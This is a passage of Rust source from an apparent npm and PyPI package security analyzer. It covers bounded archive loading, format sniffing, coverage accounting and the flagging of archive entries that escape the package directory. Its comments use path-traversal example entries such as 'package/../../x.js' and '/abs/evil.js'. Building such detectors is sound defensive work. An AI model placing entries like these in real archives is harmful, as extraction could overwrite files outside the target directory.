//! Shared plumbing of the npm and PyPI package analyzers.
//!
//! * [`load`] reads a package from a gzip tarball, a plain tar, a zip or a
//!   directory into memory, bounded in entries and bytes, ignoring macOS
//!   AppleDouble (`._name`) and PAX metadata entries. Containers are detected
//!   by their first bytes ([`sniff`]), never by file extension.
//! * [`scan_source`] looks for the malicious patterns the tools claim to
//!   detect inside source files and returns findings with file and line.
//! * [`AdvisoryDataInfo`] states where the offline advisory data comes from so
//!   an empty vulnerability list is not read as a clean bill of health.
//!
//! Nothing here touches the network.

use std::collections::{BTreeSet, HashMap, HashSet};
use std::fs::File;
use std::io::Read;
use std::path::Path;
use std::sync::OnceLock;

use crate::archive_analysis::capped_text;
use anyhow::{Context, Result};
use regex::Regex;
use serde::{Deserialize, Serialize};

/// Most entries listed from one package.
pub const MAX_LISTED_ENTRIES: usize = 50_000;
/// Most source files whose content is scanned.
pub const MAX_SCANNED_FILES: usize = 400;
/// Bytes of one file that are scanned; a longer file is scanned in its first bytes only.
pub const MAX_FILE_BYTES: usize = 1024 * 1024;
/// Bytes of source content scanned in one package.
pub const MAX_TOTAL_BYTES: usize = 16 * 1024 * 1024;
/// Largest manifest (`package.json`, `setup.py`, ...) that is read.
pub const MAX_MANIFEST_BYTES: usize = 2 * 1024 * 1024;
/// Largest dependency list (lock file, requirements file) that is read.
pub const MAX_DEPENDENCY_LIST_BYTES: u64 = 16 * 1024 * 1024;
/// Most entries of a dependency list that are analysed.
pub const MAX_DEPENDENCY_ENTRIES: usize = 20_000;

/// Read a lock or requirements file, refusing one above
/// [`MAX_DEPENDENCY_LIST_BYTES`] so a huge file cannot exhaust memory.
pub fn read_dependency_list(path: &Path) -> Result<String> {
    let name = path.file_name().and_then(|n| n.to_str()).unwrap_or("file");
    let size = std::fs::metadata(path)
        .with_context(|| format!("Cannot read {name}"))?
        .len();
    if size > MAX_DEPENDENCY_LIST_BYTES {
        anyhow::bail!(
            "{name} is {} MiB, over the {} MiB limit for dependency lists. Split it, or pass the package directory or tarball instead.",
            size / (1024 * 1024),
            MAX_DEPENDENCY_LIST_BYTES / (1024 * 1024)
        );
    }
    std::fs::read_to_string(path).with_context(|| format!("Failed to read {name} as UTF-8 text"))
}
/// Declared unpacked size at which listing an archive stops.
const MAX_DECLARED_BYTES: u64 = 1024 * 1024 * 1024;
/// Largest GNU long-name, long-link or PAX extension header that is read.
const MAX_TAR_EXTENSION_BYTES: u64 = 64 * 1024;
/// Most extension headers read from one archive.
const MAX_TAR_EXTENSIONS: usize = 100_000;
/// Most entries visited while listing one archive or directory, counting the
/// ones that are dropped (directories, metadata): a tar of empty entries
/// costs a header each.
pub(crate) const MAX_VISITED_ENTRIES: usize = 500_000;
/// Message for every tar read failure; the library's text can echo file bytes.
const TAR_DAMAGED: &str =
    "The tar archive is damaged or is not a tar archive, and could not be read to the end.";
/// Findings kept per (file, rule).
const MAX_PER_RULE_PER_FILE: usize = 3;
/// Findings kept per file.
const MAX_PER_FILE: usize = 40;
/// Statements of one attack chain (fetch, write, run) sit within this many lines.
const FLOW_WINDOW: usize = 60;
/// Longer lines (minified bundles) are not judged by the whole-file checks.
const FLOW_MAX_LINE: usize = 1000;
/// The environment and the send that carries it are this close.
const FLOW_ENV_WINDOW: usize = 8;

// ---------------------------------------------------------------------------
// Advisory data provenance
// ---------------------------------------------------------------------------

/// Where the vulnerability data behind a result comes from.
#[derive(Debug, Default, Serialize, Deserialize, Clone, PartialEq)]
pub struct AdvisoryDataInfo {
    /// What the data is.
    pub source: String,
    /// Date the table was last reviewed.
    pub last_updated: String,
    /// Publication date of the newest advisory in the table.
    pub newest_advisory: String,
    /// Packages the table has entries for.
    pub package_count: usize,
    /// Advisories in the table.
    pub advisory_count: usize,
    /// Always true: nothing is fetched.
    pub offline: bool,
    /// How to read an empty result.
    pub coverage_note: String,
}

/// What was read of the input and how much of it was scanned.
#[derive(Debug, Default, Serialize, Deserialize, Clone)]
pub struct InputInfo {
    /// `tarball`, `directory`, `zip`, `wheel`, `manifest`, `lockfile` or `requirements`.
    pub kind: String,
    /// Container format, for archives and directories.
    pub container: Option<String>,
    /// Manifest the package was identified from, path inside the package.
    pub manifest: Option<String>,
    /// Files in the package.
    pub files_total: usize,
    /// Source files whose content was scanned.
    pub files_scanned: usize,
    /// Bytes of source content scanned.
    pub bytes_scanned: usize,
    /// Source files scanned only in their first bytes.
    pub files_partial: usize,
    /// Source files not scanned because a limit was reached.
    pub files_skipped: usize,
    /// Source files were read and scanned (false for a dependency list).
    pub content_scanned: bool,
    /// Limits that applied and things that were skipped.
    pub notes: Vec<String>,
}

/// The score a package gets at least when part of it was not read.
pub const INCOMPLETE_FLOOR: f32 = 20.0;

/// The score a dependency list gets at least when one of its dependencies has a
/// known advisory: the list was not read as code and it names a vulnerable release.
pub const UNREAD_ADVISORY_FLOOR: f32 = 40.0;

/// The lowest score an input may get, with the reason, or `None` when the
/// computed score stands. An input that was not read in full (a dependency list,
/// a cut listing, skipped files) is never Safe, and a dependency list that names
/// a release with a known advisory is at least Medium.
pub fn input_floor(input: &InputInfo, has_advisory: bool) -> Option<(f32, String)> {
    if !input.content_scanned {
        let reason = if has_advisory {
            "only the dependency list was read and it names a release with a known advisory"
        } else {
            "only the dependency list was read; no source was scanned"
        };
        let floor = if has_advisory {
            UNREAD_ADVISORY_FLOOR
        } else {
            INCOMPLETE_FLOOR
        };
        return Some((floor, reason.to_string()));
    }
    input
        .incomplete_reason()
        .map(|reason| (INCOMPLETE_FLOOR, reason))
}

/// The risk level name for a score.
pub fn level_for_score(score: f32) -> &'static str {
    match score {
        x if x >= 80.0 => "Critical",
        x if x >= 60.0 => "High",
        x if x >= 40.0 => "Medium",
        x if x >= 20.0 => "Low",
        _ => "Safe",
    }
}

impl InputInfo {
    /// Why the package was not read in full (listing cut, files skipped or only
    /// partly scanned), or `None`. A verdict of Safe must not rest on this.
    pub fn incomplete_reason(&self) -> Option<String> {
        let listing_cut = self.notes.iter().any(|n| n.starts_with("listing stopped"));
        let ambiguous_end = self.notes.iter().any(|n| n.starts_with(TAR_GAP));
        if !listing_cut && !ambiguous_end && self.files_partial == 0 && self.files_skipped == 0 {
            return None;
        }
        let mut parts = Vec::new();
        if listing_cut {
            parts.push("the file listing was cut at a limit".to_string());
        }
        if ambiguous_end {
            parts.push("the archive has no clean end".to_string());
        }
        if self.files_partial > 0 {
            parts.push(format!(
                "{} source file(s) were scanned only in their first bytes",
                self.files_partial
            ));
        }
        if self.files_skipped > 0 {
            parts.push(format!(
                "{} source file(s) were not scanned",
                self.files_skipped
            ));
        }
        Some(format!("package not fully read: {}", parts.join("; ")))
    }

    /// Coverage of a loaded package.
    pub fn from_loaded(kind: &str, loaded: &LoadedPackage, manifest: Option<&str>) -> Self {
        Self {
            kind: kind.to_string(),
            container: Some(loaded.container.label().to_string()),
            manifest: manifest.map(str::to_string),
            files_total: loaded.files.len(),
            files_scanned: loaded.files_scanned,
            bytes_scanned: loaded.bytes_scanned,
            files_partial: loaded.files_partial,
            files_skipped: loaded.files_skipped,
            content_scanned: true,
            notes: loaded.notes.clone(),
        }
    }

    /// Coverage of a dependency list: no source was read.
    pub fn dependency_list(kind: &str, note: &str) -> Self {
        Self {
            kind: kind.to_string(),
            content_scanned: false,
            notes: vec![note.to_string()],
            ..Self::default()
        }
    }
}

// ---------------------------------------------------------------------------
// Containers
// ---------------------------------------------------------------------------

/// How a package is stored.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ContainerKind {
    /// gzip-compressed tar (.tgz, .tar.gz, sdist).
    TarGz,
    /// Uncompressed tar.
    Tar,
    /// zip (wheel, .zip).
    Zip,
    /// A directory on disk.
    Directory,
}

impl ContainerKind {
    /// Short name for results.
    pub const fn label(self) -> &'static str {
        match self {
            Self::TarGz => "tar.gz",
            Self::Tar => "tar",
            Self::Zip => "zip",
            Self::Directory => "directory",
        }
    }
}

/// Detect the container of a regular file from its first bytes.
///
/// `Ok(None)` means the content is none of gzip, zip or tar. Archives this
/// module cannot read (bzip2, xz, zstd, 7z, rar) are an error that names the
/// format.
pub fn sniff(path: &Path) -> Result<Option<ContainerKind>> {
    let mut file = File::open(path).with_context(|| format!("Cannot open {}", path.display()))?;
    let mut head = [0u8; 512];
    let mut filled = 0;
    while filled < head.len() {
        let n = file.read(&mut head[filled..])?;
        if n == 0 {
            break;
        }
        filled += n;
    }
    let head = &head[..filled];
    if head.starts_with(&[0x1f, 0x8b]) {
        return Ok(Some(ContainerKind::TarGz));
    }
    if head.starts_with(b"PK\x03\x04") || head.starts_with(b"PK\x05\x06") {
        return Ok(Some(ContainerKind::Zip));
    }
    if head.len() >= 262 && &head[257..262] == b"ustar" {
        return Ok(Some(ContainerKind::Tar));
    }
    let unsupported = if head.starts_with(b"BZh") {
        Some("bzip2")
    } else if head.starts_with(&[0xfd, b'7', b'z', b'X', b'Z', 0x00]) {
        Some("xz")
    } else if head.starts_with(&[0x28, 0xb5, 0x2f, 0xfd]) {
        Some("zstd")
    } else if head.starts_with(b"7z\xbc\xaf\x27\x1c") {
        Some("7z")
    } else if head.starts_with(b"Rar!") {
        Some("rar")
    } else {
        None
    };
    if let Some(format) = unsupported {
        anyhow::bail!(
            "{} is a {format} archive, which this tool cannot read. Recompress it as .tar.gz or \
             .zip, or unpack it and pass the directory.",
            path.display()
        );
    }
    Ok(None)
}

/// One file of a loaded package.
#[derive(Debug, Clone)]
pub struct LoadedFile {
    /// Path inside the package, `/`-separated, no leading `./`.
    pub path: String,
    /// Size in bytes as the container declares it.
    pub size: u64,
    /// Content, when the file is a manifest or a source file that was read.
    pub content: Option<Vec<u8>>,
    /// The content was cut at [`MAX_FILE_BYTES`].
    pub partial: bool,
    /// The entry's path as the archive spells it, only when that differs from
    /// `path` in a way that matters (an absolute path such as `/abs/evil.js`).
    pub archive_path: Option<String>,
}

/// An archive entry no `npm pack` or `sdist` writes and that a careless extractor
/// would follow out of the package directory (or link to a file outside it).
#[derive(Debug, Clone, PartialEq)]
pub struct UnsafeEntry {
    /// The path as the archive spells it (`/abs/evil.js`, `package/../../x.js`).
    pub path: String,
    /// `parent-traversal`, `absolute-path`, `symlink` or `hardlink`.
    pub kind: &'static str,
    /// Where a link points.
    pub target: Option<String>,
}

/// Longest entry path or link target copied into a finding or a note. A path
/// can be 64 KiB long and is repeated in every finding of its file.
pub(crate) const MAX_REPORTED_PATH: usize = 512;

/// Most unsafe entries kept per package.
const MAX_UNSAFE_ENTRIES: usize = 50;

pub(crate) fn unsafe_path_kind(raw: &str) -> Option<&'static str> {
    let path = raw.replace('\\', "/");
    if path.starts_with('/') || path.as_bytes().get(1) == Some(&b':') {
        return Some("absolute-path");
    }
    path.split('/')
        .any(|part| part == "..")
        .then_some("parent-traversal")
}

/// Classify one archive entry; `None` when it is an ordinary one.
fn classify_unsafe(raw: &str, kind: tar::EntryType, link: Option<String>) -> Vec<UnsafeEntry> {
    let mut out = Vec::new();
    if let Some(path_kind) = unsafe_path_kind(raw) {
        out.push(UnsafeEntry {
            path: raw.to_string(),
            kind: path_kind,
            target: None,
        });
    }
    let link_kind = match kind {
        tar::EntryType::Symlink => Some("symlink"),
        tar::EntryType::Link => Some("hardlink"),
        _ => None,
    };
    if let Some(link_kind) = link_kind {
        out.push(UnsafeEntry {
            path: raw.to_string(),
            kind: link_kind,
            target: link,
        });
    }
    out
}

impl UnsafeEntry {
    fn describe(&self) -> String {
        let path = capped_text(&self.path, MAX_REPORTED_PATH);
        let target = self
            .target
            .as_ref()
            .map(|target| capped_text(target, MAX_REPORTED_PATH));
        match (self.kind, target) {
            ("symlink", Some(target)) => format!("symlink {path} -> {target}"),
            ("hardlink", Some(target)) => format!("hard link {path} -> {target}"),
            ("symlink", None) => format!("symlink {path}"),
            ("hardlink", None) => format!("hard link {path}"),
            ("absolute-path", _) => format!("absolute path {path}"),
            _ => format!("path with .. {path}"),
        }
    }
}

/// Findings for the unsafe entries of a package archive: one per entry, High. A
/// real `npm pack` tarball or Python sdist never has such entries.
pub fn unsafe_entry_findings(loaded: &LoadedPackage) -> Vec<SourceFinding> {
    loaded
        .unsafe_entries
        .iter()
        .map(|entry| {
            let rule = match entry.kind {
                "parent-traversal" => "Archive entry escapes the package directory",
                "absolute-path" => "Archive entry with an absolute path",
                "symlink" => "Symlink in a package archive",
                _ => "Hard link in a package archive",
            };
            SourceFinding {
                rule: rule.to_string(),
                category: "unsafe-path".to_string(),
                severity: "High".to_string(),
                file: capped_text(&entry.path, MAX_REPORTED_PATH),
                line: 1,
                evidence: entry.describe().chars().take(160).collect(),
                in_comment: false,
            }
        })
        .collect()
}

/// How many archive entries have an unsafe finding, and how many findings that is
/// (one entry can have an unsafe path and an unsafe link target).
#[derive(Debug, Default, Clone, Copy)]
struct UnsafeCounts {
    entries: usize,
    findings: usize,
}

/// Count the findings of one entry, and keep as many as still fit under the cap.
fn record_unsafe(found: Vec<UnsafeEntry>, kept: &mut Vec<UnsafeEntry>, counts: &mut UnsafeCounts) {
    if found.is_empty() {
        return;
    }
    counts.entries += 1;
    counts.findings += found.len();
    let room = MAX_UNSAFE_ENTRIES.saturating_sub(kept.len());
    kept.extend(found.into_iter().take(room));
}

/// The sentence that says findings were cut, empty when none were.
fn unsafe_cap_sentence(findings: usize, kept: usize) -> String {
    let unlisted = findings.saturating_sub(kept);
    if unlisted == 0 {
        return String::new();
    }
    let verb = if unlisted == 1 { "is" } else { "are" };
    format!(" Only the first {kept} are listed as findings; {unlisted} more {verb} not listed.")
}

/// One note for a package archive's unsafe entries, `None` when there are none.
/// The counts are the true numbers in the archive, which can be more than the
/// `MAX_UNSAFE_ENTRIES` findings that are kept and listed. When every unsafe entry
/// has one finding the two numbers are the same and the note names only entries.
pub fn unsafe_entry_note(loaded: &LoadedPackage) -> Option<String> {
    let kept = loaded.unsafe_entries.len();
    let findings = loaded.unsafe_findings_total.max(kept);
    if findings == 0 {
        return None;
    }
    let entries = match loaded.unsafe_entries_total {
        0 => findings,
        n => n.min(findings),
    };
    let shown: Vec<String> = loaded
        .unsafe_entries
        .iter()
        .take(5)
        .map(UnsafeEntry::describe)
        .collect();
    let more = findings.saturating_sub(shown.len());
    let tail = if more > 0 {
        format!(" and {more} more")
    } else {
        String::new()
    };
    let counted = if entries == findings {
        format!("{entries} entries leave the package directory or link outside it")
    } else {
        format!(
            "{entries} entries leave the package directory or link outside it ({findings} findings, because an entry can have an unsafe path and an unsafe link target)"
        )
    };
    Some(format!(
        "UNSAFE ARCHIVE ENTRIES: {counted}: {}{tail}. A tarball made by npm pack or an sdist never has such entries; extracting it could write outside the target directory.{}",
        shown.join("; "),
        unsafe_cap_sentence(findings, kept)
    ))
}

/// A package read into memory.
#[derive(Debug, Clone)]
pub struct LoadedPackage {
    /// How it was stored.
    pub container: ContainerKind,
    /// Every regular file, in container order (metadata entries excluded).
    pub files: Vec<LoadedFile>,
    /// What was skipped or cut, in words.
    pub notes: Vec<String>,
    /// Listing stopped at [`MAX_LISTED_ENTRIES`] or the declared-size limit.
    pub listing_truncated: bool,
    /// Source files whose content was read.
    pub files_scanned: usize,
    /// Bytes of source content read.
    pub bytes_scanned: usize,
    /// Source files read only in part.
    pub files_partial: usize,
    /// Source files not read because a limit was reached.
    pub files_skipped: usize,
    /// Archive entries with `..` or absolute paths, and links (tar and zip only).
    /// At most `MAX_UNSAFE_ENTRIES` are kept; see `unsafe_entries_total`.
    pub unsafe_entries: Vec<UnsafeEntry>,
    /// How many archive entries have at least one unsafe finding, counting those past
    /// the cap.
    pub unsafe_entries_total: usize,
    /// How many unsafe findings the archive holds, counting those past the cap. An
    /// entry with an unsafe path and an unsafe link target has two.
    pub unsafe_findings_total: usize,
}

impl LoadedFile {
    /// The path to show: the archive's own spelling when it was an unsafe one.
    pub fn display_path(&self) -> &str {
        self.archive_path.as_deref().unwrap_or(&self.path)
    }
}

impl LoadedPackage {
    /// The last file with this exact path (a later archive entry replaces an earlier one).
    pub fn file(&self, path: &str) -> Option<&LoadedFile> {
        self.files.iter().rev().find(|f| f.path == path)
    }

    /// The text of a loaded file, decoded leniently.
    pub fn text(&self, path: &str) -> Option<String> {
        self.file(path)
            .and_then(|f| f.content.as_deref())
            .map(|bytes| String::from_utf8_lossy(bytes).into_owned())
    }
}

/// Which files of a package to read.
pub struct Selector {
    /// Manifests: always read (up to [`MAX_MANIFEST_BYTES`]).
    pub is_manifest: fn(&str) -> bool,
    /// Source files: read in order of depth, within the scan limits.
    pub is_source: fn(&str) -> bool,
}

/// True when the name is one macOS adds next to real files: an AppleDouble
/// `._name`, a `__MACOSX/` tree or `.DS_Store`. A name alone is not proof: see
/// [`is_appledouble`], which checks the content before the entry is dropped.
pub fn is_metadata_entry(path: &str) -> bool {
    let name = path.rsplit('/').next().unwrap_or(path);
    name.starts_with("._")
        || path.starts_with("__MACOSX/")
        || path.contains("/__MACOSX/")
        || name == ".DS_Store"
}

/// Magic number that starts every AppleDouble file.
const APPLEDOUBLE_MAGIC: [u8; 4] = [0x00, 0x05, 0x16, 0x07];

/// True when the first bytes of a file are an AppleDouble header (or the file
/// is `.DS_Store`, which holds no code). A file merely named `._payload.js`
/// whose content is something else is a real file and must be listed and read.
pub fn is_appledouble(path: &str, head: &[u8]) -> bool {
    path.rsplit('/').next() == Some(".DS_Store") || head.starts_with(&APPLEDOUBLE_MAGIC)
}

/// Read up to four bytes from the start of an entry.
fn read_head(reader: &mut dyn Read) -> Vec<u8> {
    let mut head = [0u8; 4];
    let mut filled = 0;
    while filled < head.len() {
        match reader.read(&mut head[filled..]) {
            Ok(0) | Err(_) => break,
            Ok(n) => filled += n,
        }
    }
    head[..filled].to_vec()
}

/// One spelling per extracted file: an extractor writes `a//b` and `a/./b` to
/// `a/b`, so a later entry spelled that way must replace the earlier one here
/// too. `..` is kept, it is reported as an unsafe path.
fn normalise_entry_path(raw: &str) -> String {
    raw.replace('\\', "/")
        .split('/')
        .filter(|part| !matches!(*part, "" | "."))
        .collect::<Vec<_>>()
        .join("/")
}

/// Directories a directory scan does not descend into.
pub(crate) const SKIPPED_DIRS: &[&str] = &[
    "node_modules",
    ".git",
    "__pycache__",
    ".venv",
    "venv",
    ".tox",
    ".mypy_cache",
    ".pytest_cache",
];

struct Listed {
    path: String,
    size: u64,
    ordinal: usize,
    /// The archive's own spelling of an unsafe path.
    raw: Option<String>,
}

/// Read a package.
pub fn load(path: &Path, container: ContainerKind, select: &Selector) -> Result<LoadedPackage> {
    load_selected(path, container, select, false).map(|(package, _)| package)
}

/// Cargo code may include any file by path, including empty files and files
/// that look like macOS metadata. Keep all regular members within the budget.
/// The second result is true when the container has bytes or entries that were
/// not covered, or no proper end (see [`TarWalk::gaps`]).
pub(crate) fn load_crate(path: &Path, select: &Selector) -> Result<(LoadedPackage, bool)> {
    load_selected(path, ContainerKind::TarGz, select, true)
}

fn load_selected(
    path: &Path,
    container: ContainerKind,
    select: &Selector,
    all_regular: bool,
) -> Result<(LoadedPackage, bool)> {
    let mut notes = Vec::new();
    let mut unsafe_entries: Vec<UnsafeEntry> = Vec::new();
    let mut unsafe_counts = UnsafeCounts::default();
    let ((listed, listing_truncated, ignored), gaps) = match container {
        ContainerKind::Directory => (list_dir(path, &mut notes)?, Vec::new()),
        ContainerKind::TarGz | ContainerKind::Tar => list_tar(
            path,
            container,
            &mut unsafe_entries,
            &mut unsafe_counts,
            all_regular,
        )?,
        ContainerKind::Zip => (
            list_zip(path, &mut unsafe_entries, &mut unsafe_counts)?,
            Vec::new(),
        ),
    };
    let has_gaps = !gaps.is_empty();
    notes.extend(gaps);
    listing_notes(&mut notes, ignored, listing_truncated);
    let mut plan = ReadPlan::select(&listed, select, all_regular, &mut notes);
    let contents = match container {
        ContainerKind::Directory => read_dir_files(path, &listed, &plan.want)?,
        ContainerKind::TarGz | ContainerKind::Tar => read_tar_files(path, container, &plan.want)?,
        ContainerKind::Zip => read_zip_files(path, &plan.want)?,
    };

    plan.account_for_unread(&listed, select, &contents, &mut notes);
    let files = assemble_files(listed, select, contents, &unsafe_entries);
    let package = LoadedPackage {
        container,
        files,
        notes,
        listing_truncated,
        files_scanned: plan.files_scanned,
        bytes_scanned: plan.bytes_scanned,
        files_partial: plan.files_partial,
        files_skipped: plan.files_skipped,
        unsafe_entries,
        unsafe_entries_total: unsafe_counts.entries,
        unsafe_findings_total: unsafe_counts.findings,
    };
    Ok((package, has_gaps))
}

fn listing_notes(notes: &mut Vec<String>, ignored: usize, listing_truncated: bool) {
    if ignored > 0 {
        notes.push(format!(
            "ignored {ignored} macOS AppleDouble / PAX metadata entries"
        ));
    }
    if listing_truncated {
        notes.push(format!(
            "listing stopped at a limit ({MAX_LISTED_ENTRIES} files listed, {MAX_VISITED_ENTRIES} entries visited, {} MiB declared or {} MiB of long-name and PAX headers); the rest of the package was not examined",
            MAX_DECLARED_BYTES / (1024 * 1024),
            MAX_TAR_EXTENSION_TOTAL / (1024 * 1024)
        ));
    }
}

#[derive(Default)]
struct ReadPlan {
    want: HashSet<usize>,
    files_scanned: usize,
    bytes_scanned: usize,
    files_partial: usize,
    files_skipped: usize,
}

impl ReadPlan {
    fn select(
        listed: &[Listed],
        select: &Selector,
        all_regular: bool,
        notes: &mut Vec<String>,
    ) -> Self {
        // Decide what to read. Later entries with the same path replace earlier ones.
        let mut last_for_path: HashMap<&str, usize> = HashMap::new();
        for (index, entry) in listed.iter().enumerate() {
            last_for_path.insert(entry.path.as_str(), index);
        }
        let mut manifests = 0usize;
        let mut plan = Self::default();
        let mut sources: Vec<usize> = Vec::new();
        for (index, entry) in listed.iter().enumerate() {
            if last_for_path.get(entry.path.as_str()) != Some(&index) {
                continue;
            }
            if (select.is_manifest)(&entry.path) {
                if entry.size <= MAX_MANIFEST_BYTES as u64 && manifests < 64 {
                    manifests += 1;
                    plan.want.insert(entry.ordinal);
                    // A manifest that is also source (setup.py) is read and scanned
                    // like any source file: the counters must include it.
                    if (select.is_source)(&entry.path) {
                        plan.files_scanned += 1;
                        plan.bytes_scanned += entry.size as usize;
                    }
                } else {
                    plan.files_skipped += 1;
                    notes.push(format!(
                        "manifest {} is larger than {MAX_MANIFEST_BYTES} bytes or beyond the 64 manifests read; it was not read",
                        capped_text(&entry.path, MAX_REPORTED_PATH)
                    ));
                }
            } else if (select.is_source)(&entry.path) {
                sources.push(index);
            }
        }
        plan.select_sources(listed, sources, all_regular, notes);
        plan
    }

    fn select_sources(
        &mut self,
        listed: &[Listed],
        mut sources: Vec<usize>,
        all_regular: bool,
        notes: &mut Vec<String>,
    ) {
        sources.sort_by_key(|&i| (listed[i].path.matches('/').count(), listed[i].path.clone()));
        let manifests_unread = self.files_skipped;
        for &index in &sources {
            let entry = &listed[index];
            let take = (entry.size as usize).min(MAX_FILE_BYTES);
            if self.files_scanned >= MAX_SCANNED_FILES
                || self.bytes_scanned + take > MAX_TOTAL_BYTES
            {
                self.files_skipped += 1;
                continue;
            }
            if !all_regular && entry.size == 0 {
                continue;
            }
            self.files_scanned += 1;
            self.bytes_scanned += take;
            if entry.size as usize > MAX_FILE_BYTES {
                self.files_partial += 1;
            }
            self.want.insert(entry.ordinal);
        }
        if self.files_skipped > manifests_unread {
            notes.push(format!(
                "{} source files were not read: scan limit of {MAX_SCANNED_FILES} files / {} MiB reached (shallowest files are read first)",
                self.files_skipped - manifests_unread,
                MAX_TOTAL_BYTES / (1024 * 1024)
            ));
        }
        if self.files_partial > 0 {
            notes.push(format!(
                "{} source files are larger than {MAX_FILE_BYTES} bytes and were scanned only in their first {MAX_FILE_BYTES} bytes", self.files_partial
            ));
        }
    }

    fn account_for_unread(
        &mut self,
        listed: &[Listed],
        select: &Selector,
        contents: &HashMap<usize, Vec<u8>>,
        notes: &mut Vec<String>,
    ) {
        // The counters above were raised when files were selected. A selected file
        // that came back without content (permission denied, removed since the
        // listing, a damaged archive member, blocked by a security agent) was not
        // scanned: take it out of the scanned counters and count it as not read, so
        // coverage stays honest and the incomplete-package floor applies.
        let mut unread: Vec<&str> = Vec::new();
        for entry in listed {
            if !self.want.contains(&entry.ordinal) || contents.contains_key(&entry.ordinal) {
                continue;
            }
            unread.push(&entry.path);
            if (select.is_source)(&entry.path) {
                let manifest = (select.is_manifest)(&entry.path);
                let counted = if manifest {
                    entry.size as usize
                } else {
                    (entry.size as usize).min(MAX_FILE_BYTES)
                };
                self.files_scanned = self.files_scanned.saturating_sub(1);
                self.bytes_scanned = self.bytes_scanned.saturating_sub(counted);
                if !manifest && entry.size as usize > MAX_FILE_BYTES {
                    self.files_partial = self.files_partial.saturating_sub(1);
                }
            }
        }
        if let Some(first) = unread.first() {
            self.files_skipped += unread.len();
            let shown: String = first.chars().take(200).collect();
            notes.push(format!(
                "{} source files could not be read: {shown}{}. They are not counted as scanned; check the permissions of the package or whether something is blocking access to it, then analyze it again.",
                unread.len(),
                if unread.len() > 1 { " and others" } else { "" }
            ));
        }
    }
}

fn assemble_files(
    listed: Vec<Listed>,
    select: &Selector,
    mut contents: HashMap<usize, Vec<u8>>,
    unsafe_entries: &[UnsafeEntry],
) -> Vec<LoadedFile> {
    let mut files: Vec<LoadedFile> = listed
        .into_iter()
        .map(|entry| {
            let content = contents.remove(&entry.ordinal);
            let limit = if (select.is_manifest)(&entry.path) {
                MAX_MANIFEST_BYTES
            } else {
                MAX_FILE_BYTES
            };
            LoadedFile {
                partial: entry.size as usize > limit && content.is_some(),
                path: entry.path,
                size: entry.size,
                content,
                archive_path: entry.raw,
            }
        })
        .collect();
    // Links carry no content, but a package that holds one should show it in its
    // file list (unless a regular file of the same name replaces it).
    let regular: HashSet<String> = files.iter().map(|f| f.path.clone()).collect();
    for entry in unsafe_entries {
        if matches!(entry.kind, "symlink" | "hardlink") {
            let path = normalise_entry_path(&entry.path);
            if !regular.contains(&path) {
                files.push(LoadedFile {
                    path,
                    size: 0,
                    content: None,
                    partial: false,
                    archive_path: None,
                });
            }
        }
    }

    files
}

type Listing = (Vec<Listed>, bool, usize);

fn list_dir(dir: &Path, notes: &mut Vec<String>) -> Result<Listing> {
    let mut listed = Vec::new();
    let mut truncated = false;
    let mut ignored = 0usize;
    let mut skipped_dirs: BTreeSet<String> = BTreeSet::new();
    let walker = walkdir::WalkDir::new(dir)
        .follow_links(false)
        .max_open(10)
        .sort_by_file_name()
        .into_iter()
        .filter_entry(|entry| {
            entry.depth() == 0
                || !(entry.file_type().is_dir()
                    && SKIPPED_DIRS.contains(&entry.file_name().to_string_lossy().as_ref()))
        });
    let mut visited = 0usize;
    for entry in walker {
        let Ok(entry) = entry else { continue };
        visited += 1;
        if visited > MAX_VISITED_ENTRIES {
            truncated = true;
            break;
        }
        if !entry.file_type().is_file() {
            continue;
        }
        let relative = entry
            .path()
            .strip_prefix(dir)
            .unwrap_or(entry.path())
            .to_string_lossy()
            .into_owned();
        let relative = normalise_entry_path(&relative);
        if is_metadata_entry(&relative) {
            let head =
                File::open(entry.path()).map_or_else(|_| Vec::new(), |mut f| read_head(&mut f));
            if is_appledouble(&relative, &head) {
                ignored += 1;
                continue;
            }
        }
        if listed.len() >= MAX_LISTED_ENTRIES {
            truncated = true;
            break;
        }
        let size = entry.metadata().map_or(0, |m| m.len());
        let ordinal = listed.len();
        listed.push(Listed {
            path: relative,
            size,
            ordinal,
            raw: None,
        });
    }
    // Say which well-known directories were left out, when they exist.
    for name in SKIPPED_DIRS {
        if dir.join(name).is_dir() {
            skipped_dirs.insert((*name).to_string());
        }
    }
    if !skipped_dirs.is_empty() {
        notes.push(format!(
            "directories not scanned: {}. Pass a package directory inside node_modules or site-packages to analyze an installed dependency.",
            skipped_dirs.into_iter().collect::<Vec<_>>().join(", ")
        ));
    }
    Ok((listed, truncated, ignored))
}

fn read_dir_files(
    dir: &Path,
    listed: &[Listed],
    want: &HashSet<usize>,
) -> Result<HashMap<usize, Vec<u8>>> {
    let wanted: Vec<&Listed> = listed
        .iter()
        .filter(|entry| want.contains(&entry.ordinal))
        .collect();
    // Opening a file can wait on the file system or on a security agent that
    // inspects every open, with the CPU idle: read the files from a few threads.
    const READERS: usize = 8;
    let chunk = wanted.len().div_ceil(READERS).max(1);
    let mut out = HashMap::new();
    std::thread::scope(|scope| {
        let handles: Vec<_> = wanted
            .chunks(chunk)
            .map(|part| {
                scope.spawn(move || {
                    part.iter()
                        .filter_map(|entry| {
                            read_dir_file(&dir.join(&entry.path)).map(|buf| (entry.ordinal, buf))
                        })
                        .collect::<Vec<_>>()
                })
            })
            .collect();
        for handle in handles {
            if let Ok(rows) = handle.join() {
                out.extend(rows);
            }
        }
    });
    Ok(out)
}

/// The leading bytes of one regular file of a directory, or `None`.
fn read_dir_file(full: &Path) -> Option<Vec<u8>> {
    // The listing did not follow links; do not follow one that appeared since.
    let metadata = std::fs::symlink_metadata(full).ok()?;
    if !metadata.is_file() {
        return None;
    }
    let file = File::open(full).ok()?;
    let mut buf = Vec::new();
    file.take(MAX_MANIFEST_BYTES.max(MAX_FILE_BYTES) as u64)
        .read_to_end(&mut buf)
        .ok()?;
    Some(buf)
}

/// Most bytes of the (decompressed) stream one tar walk reads: the declared
/// data, the extension headers and an allowance for the 512-byte headers.
/// Zero blocks are not entries, so no entry budget counts them; this does.
const MAX_TAR_STREAM_BYTES: u64 = MAX_DECLARED_BYTES + MAX_TAR_EXTENSION_TOTAL + 64 * 1024 * 1024;

/// Reader that reports end of stream once `left` bytes are read, and says so.
struct BudgetReader {
    inner: Box<dyn Read + Send>,
    left: u64,
    exhausted: std::sync::Arc<std::sync::atomic::AtomicBool>,
}

impl Read for BudgetReader {
    fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
        if self.left == 0 {
            self.exhausted
